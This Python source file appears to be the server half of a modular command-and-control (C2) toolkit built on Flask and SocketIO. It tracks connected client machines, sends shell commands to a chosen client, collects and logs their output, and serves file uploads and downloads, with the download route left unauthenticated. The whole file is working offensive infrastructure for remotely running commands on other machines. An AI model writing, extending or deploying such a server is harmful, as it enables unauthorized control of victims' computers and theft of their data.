import logging
from flask import Flask, request, jsonify, send_from_directory
from flask_socketio import SocketIO
from flask_cors import CORS

from .config import Config
from .utils import require_auth
from .managers.client_manager import ClientManager
from .managers.command_manager import CommandManager
from .managers.file_manager import FileManager

class C2Server:
    def __init__(self):
        # 1. Setup Environment
        Config.init_dirs()
        
        # 2. Init Flask & SocketIO
        self.app = Flask(__name__)
        self.app.config['SECRET_KEY'] = Config.SECRET_KEY
        self.app.config['UPLOAD_FOLDER'] = Config.UPLOAD_FOLDER
        
        # Enable CORS for Web/Sidebar integration
        CORS(self.app, resources={r"/*": {"origins": "*", "allow_headers": ["Content-Type", "X-Auth-Token"]}})
        
        self.socketio = SocketIO(self.app, cors_allowed_origins="*", async_mode='threading', max_http_buffer_size=100*1024*1024)

        # 3. Instantiate Managers
        self.client_mgr = ClientManager(Config.CLIENTS_DB)
        self.cmd_mgr = CommandManager()
        self.file_mgr = FileManager(Config.UPLOAD_FOLDER)

        # 4. Bind Routes & Events
        self._register_routes()
        self._register_socket_events()

    def _register_routes(self):
        
        # --- API Routes ---
        @self.app.route('/api/clients', methods=['GET', 'OPTIONS'])
        @require_auth
        def api_clients():
            return jsonify(self.client_mgr.get_all_clients())

        @self.app.route('/api/exec', methods=['POST', 'OPTIONS'])
        @require_auth
        def api_exec():
            data = request.json
            target = data.get('target')
            sid = self.client_mgr.get_sid(target)
            
            if sid:
                self.cmd_mgr.prepare_command(target)
                self.socketio.emit('exec_cmd', data, room=sid)
                return jsonify({"status": "sent"})
            return jsonify({"error": "Offline"}), 404

        @self.app.route('/api/get_output/<target>', methods=['GET', 'OPTIONS'])
        @require_auth
        def api_output(target):
            res = self.cmd_mgr.get_result(target)
            if res:
                return jsonify({"status": "ready", "data": res})
            return jsonify({"status": "pending"})

        # --- File Routes ---
        @self.app.route('/upload', methods=['POST', 'OPTIONS'])
        @require_auth
        def route_upload():
            success, msg = self.file_mgr.save_upload(request.files.get('file'))
            return (msg, 200) if success else (msg, 500)

        @self.app.route('/download/<filename>')
        def route_download(filename):
            return send_from_directory(Config.UPLOAD_FOLDER, filename)

    def _register_socket_events(self):
        
        @self.socketio.on('register')
        def on_register(data):
            self.client_mgr.register_client(request.sid, data, request.remote_addr)
            print(f"[+] Client Online: {data.get('name')}")

        @self.socketio.on('disconnect')
        def on_disconnect():
            name = self.client_mgr.disconnect_client(request.sid)
            if name: print(f"[-] Client Offline: {name}")

        @self.socketio.on('cmd_result')
        def on_result(data):
            client_name = data.get('client')
            output = data.get('output')
            cwd = data.get('cwd')

            # 1. Store in CommandManager (for Immediate response)
            self.cmd_mgr.store_result(client_name, output, cwd)
            
            # Log the output automatically
            self.client_mgr.log_activity(client_name, "command_output", output)
            
            

    def run(self):
        print(f"{'='*50}")
        print(f" MODULAR C2 SERVER RUNNING")
        print(f" Auth Token: {Config.AUTH_TOKEN}")
        print(f"{'='*50}")
        logging.getLogger('werkzeug').setLevel(logging.ERROR)
        self.socketio.run(self.app, host=Config.HOST, port=Config.PORT)